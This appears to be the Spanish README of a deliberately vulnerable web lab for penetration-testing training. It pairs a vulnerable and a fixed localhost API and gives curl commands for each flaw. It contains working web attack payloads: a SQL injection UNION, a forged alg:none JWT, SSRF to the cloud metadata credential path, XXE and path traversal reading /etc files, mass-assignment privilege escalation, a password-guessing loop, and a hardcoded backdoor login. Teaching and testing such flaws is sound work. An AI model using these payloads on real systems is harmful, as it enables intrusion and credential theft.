# Laboratorio vulnerable (VAPT)

> ⚠️ **ADVERTENCIA**
> Este proyecto contiene vulnerabilidades **a proposito** (SQL injection, SSRF, XXE,
> credenciales en el codigo, etc.). Es material de entrenamiento.
> **NUNCA lo expongas a una red, a internet ni a un entorno real.** Todo escucha
> solo en `127.0.0.1`. Los datos son ficticios. Al terminar, apaga y limpia (abajo).

Cada fallo existe en **dos versiones** que corren la misma imagen:

| Modo         | URL base                 | `LAB_MODE`   |
|--------------|--------------------------|--------------|
| Vulnerable   | `http://127.0.0.1:4000`  | `vulnerable` |
| Corregido    | `http://127.0.0.1:4001`  | `fixed`      |

Prefijo de la API: `/api`. Comprobar: `curl http://127.0.0.1:4000/api/health`.

---

## Arrancar

```bash
cd vulnerable-lab/app && npm install && npm run env   # crea ../.env con claves aleatorias
cd ..                                                  # a vulnerable-lab/
docker compose up --build -d                           # levanta db, metadata, seed, 4000 y 4001
```

`seed` crea el esquema y carga datos ficticios. Espera unos segundos y verifica:

```bash
curl -s http://127.0.0.1:4000/api/health   # {"status":"ok","mode":"vulnerable"}
curl -s http://127.0.0.1:4001/api/health   # {"status":"ok","mode":"fixed"}
```

### Usuarios de demo (reclutadores)

| email             | contrasena           | rol       |
|-------------------|----------------------|-----------|
| `dana@lab.local`  | `dana-password-123`  | recruiter |
| `omar@lab.local`  | `omar-password-456`  | recruiter |
| `admin@lab.local` | `admin-root-789`     | admin     |

Postulaciones de demo: `a1`, `a2` (de Dana/`r1`), `a3` (de Omar/`r2`).

---

## Probar cada fallo a mano

Para cada uno: primero contra **4000** (debe funcionar el ataque), luego contra **4001**
(debe fallar / bloquearse). Cambia solo el puerto.

### V01 · SQL injection (CWE-89)
```bash
# 4000: el UNION filtra correos y contrasenas de la tabla recruiters
curl -s --get http://127.0.0.1:4000/api/candidates/search \
  --data-urlencode "role=x' UNION SELECT id,email,password FROM recruiters-- "
# -> veras filas con dana@lab.local / dana-password-123 ...
# 4001: misma peticion -> [] (consulta parametrizada, no inyecta)
curl -s --get http://127.0.0.1:4001/api/candidates/search \
  --data-urlencode "role=x' UNION SELECT id,email,password FROM recruiters-- "
```

### V02 · JWT alg:none (CWE-345)
```bash
# Forja un token de admin sin firma (header alg:none)
H=$(node -e "process.stdout.write(Buffer.from('{\"alg\":\"none\",\"typ\":\"JWT\"}').toString('base64url'))")
B=$(node -e "process.stdout.write(Buffer.from('{\"sub\":\"r3\",\"role\":\"admin\"}').toString('base64url'))")
TOKEN="$H.$B."
curl -s http://127.0.0.1:4000/api/me -H "Authorization: Bearer $TOKEN"   # -> role admin (aceptado)
curl -s http://127.0.0.1:4001/api/me -H "Authorization: Bearer $TOKEN"   # -> 401 Token invalido
```

### V03 · SSRF (CWE-918)
```bash
URL="http://169.254.169.254/latest/meta-data/iam/security-credentials/fake-lab-role"
curl -s --get http://127.0.0.1:4000/api/fetch --data-urlencode "url=$URL"   # -> credenciales (falsas) del IMDS
curl -s --get http://127.0.0.1:4001/api/fetch --data-urlencode "url=$URL"   # -> 400 destino interno bloqueado
```

### V04 · XXE (CWE-611)
```bash
XML='<?xml version="1.0"?><!DOCTYPE cv [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><cv><name>&xxe;</name></cv>'
curl -s -X POST http://127.0.0.1:4000/api/cv/import -H 'Content-Type: application/xml' --data-binary "$XML"   # -> {"name":"<hostname>"}
curl -s -X POST http://127.0.0.1:4001/api/cv/import -H 'Content-Type: application/xml' --data-binary "$XML"   # -> 400 DOCTYPE no permitido
# XML legitimo en 4001 sigue OK:
curl -s -X POST http://127.0.0.1:4001/api/cv/import -H 'Content-Type: application/xml' --data-binary '<cv><name>Ana</name></cv>'
```

### V05 · Mass assignment (CWE-915)
El registro acepta un `password` opcional para crear cuenta de candidato. Con asignación masiva
el atacante se auto-asigna `access_level:"admin"`, y la zona `/api/admin/*` (que lee ese campo en
la BD) se vuelve accesible: escalada real. El PoC `poc/v05-mass-assignment.sh` prueba la cadena
completa. Resumen manual:
```bash
# Vulnerable: registrarse como admin y usar la zona de administración
curl -s -X POST http://127.0.0.1:4000/api/candidates -H 'Content-Type: application/json' \
  -d '{"name":"Mallory","email":"m@evil.test","password":"Clave-Lab-123","access_level":"admin"}'  # -> "admin"
TOK=$(curl -s -X POST http://127.0.0.1:4000/api/auth/candidate-login -H 'Content-Type: application/json' \
  -d '{"email":"m@evil.test","password":"Clave-Lab-123"}' | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
curl -s http://127.0.0.1:4000/api/admin/candidates -H "Authorization: Bearer $TOK"  # -> 200 + PII de todos
# Fixed: el mismo registro queda como candidate y /admin responde 403
curl -s -X POST http://127.0.0.1:4001/api/candidates -H 'Content-Type: application/json' \
  -d '{"name":"Mallory","email":"m@evil.test","password":"Clave-Lab-123","access_level":"admin"}'  # -> "candidate"
```

### V06 · Path traversal (CWE-22)
```bash
curl -s --get http://127.0.0.1:4000/api/files --data-urlencode "file=../../../../../../etc/passwd"   # -> /etc/passwd
curl -s "http://127.0.0.1:4001/api/files?file=..%2f..%2f..%2fetc%2fpasswd"                            # -> 400
curl -s "http://127.0.0.1:4001/api/files?file=lucia-ferro.txt"                                        # -> CV legitimo (OK)
```

### V07 · Sin rate limit en login (CWE-307)
```bash
# 4000: repite intentos sin bloqueo (siempre 401 hasta acertar)
for p in 123456 password qwerty admin letmein dana-password-123; do
  curl -s -o /dev/null -w "%{http_code} " -X POST http://127.0.0.1:4000/api/auth/login \
    -H 'Content-Type: application/json' -d "{\"email\":\"dana@lab.local\",\"password\":\"$p\"}"
done; echo
# 4001: tras 5 fallidos -> 429 Too Many Requests
for i in $(seq 7); do
  curl -s -o /dev/null -w "%{http_code} " -X POST http://127.0.0.1:4001/api/auth/login \
    -H 'Content-Type: application/json' -d '{"email":"x@lab.local","password":"mal"}'
done; echo
```

### V08 · PII en logs (CWE-359 / Ley 1581)
```bash
curl -s -o /dev/null -X POST http://127.0.0.1:4000/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"ana@example.com","password":"Secreta123"}'
docker compose logs vulnerable | grep "intento de login" | tail -1   # -> correo y contrasena EN CLARO
docker compose logs fixed      | grep "intento de login" | tail -1   # -> enmascarados: a***@example.com / ***
```

### V09 · IDOR (CWE-639)
```bash
TOK=$(curl -s -X POST http://127.0.0.1:4000/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"dana@lab.local","password":"dana-password-123"}' | node -pe "JSON.parse(require('fs').readFileSync(0)).token")
curl -s http://127.0.0.1:4000/api/applications/a3 -H "Authorization: Bearer $TOK"   # -> nota privada de Omar (fuga)
# En 4001, con un token de dana de 4001, a3 responde 403 y a1 (propia) responde 200.
```

### V10 · Credencial hardcodeada (CWE-798)
```bash
curl -s -X POST http://127.0.0.1:4000/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"intruso@lab.local","password":"Adm1n-Lab-2026!"}'   # -> token de admin (backdoor)
curl -s -X POST http://127.0.0.1:4001/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"intruso@lab.local","password":"Adm1n-Lab-2026!"}'   # -> 401 (lee el secreto del entorno)
```

### Bonus
```bash
# B01 Stored XSS: crea un candidato con <script> y abre su "card"
ID=$(curl -s -X POST http://127.0.0.1:4000/api/candidates -H 'Content-Type: application/json' \
  -d '{"name":"x","summary":"<script>alert(1)</script>"}' | node -pe "JSON.parse(require('fs').readFileSync(0)).id")
curl -s http://127.0.0.1:4000/api/candidates/$ID/card   # -> <script> sin escapar | en 4001 va escapado

# B02 Open redirect
curl -s -o /dev/null -w "%{redirect_url}\n" "http://127.0.0.1:4000/api/go?url=https://evil.example"   # -> redirige afuera
curl -s "http://127.0.0.1:4001/api/go?url=https://evil.example"                                        # -> 400

# B03 CORS
curl -s -D - -o /dev/null http://127.0.0.1:4000/api/health -H 'Origin: https://evil.example' | grep -i access-control
curl -s -D - -o /dev/null http://127.0.0.1:4001/api/health -H 'Origin: https://evil.example' | grep -i access-control || echo "sin ACAO (OK)"
```

---

## PoC y pruebas automatizadas

```bash
cd vulnerable-lab/poc && ./run-all.sh          # tabla y evidencia en docs/vapt/evidence/
./v03-ssrf.sh vulnerable                        # un PoC suelto (sale 0 si pasa lo esperado)
cd ../app && npm test                           # 26 pruebas (node:test) contra 4000 y 4001
```

---

## Apagar y limpiar

```bash
cd vulnerable-lab
docker compose down -v        # para y borra contenedores, red y el volumen de MySQL del lab
# (opcional) borrar imagenes del lab:
docker image rm vulnerable-lab-vulnerable vulnerable-lab-fixed vulnerable-lab-metadata vulnerable-lab-seed 2>/dev/null || true
rm -f .env                    # borra las claves locales generadas
```
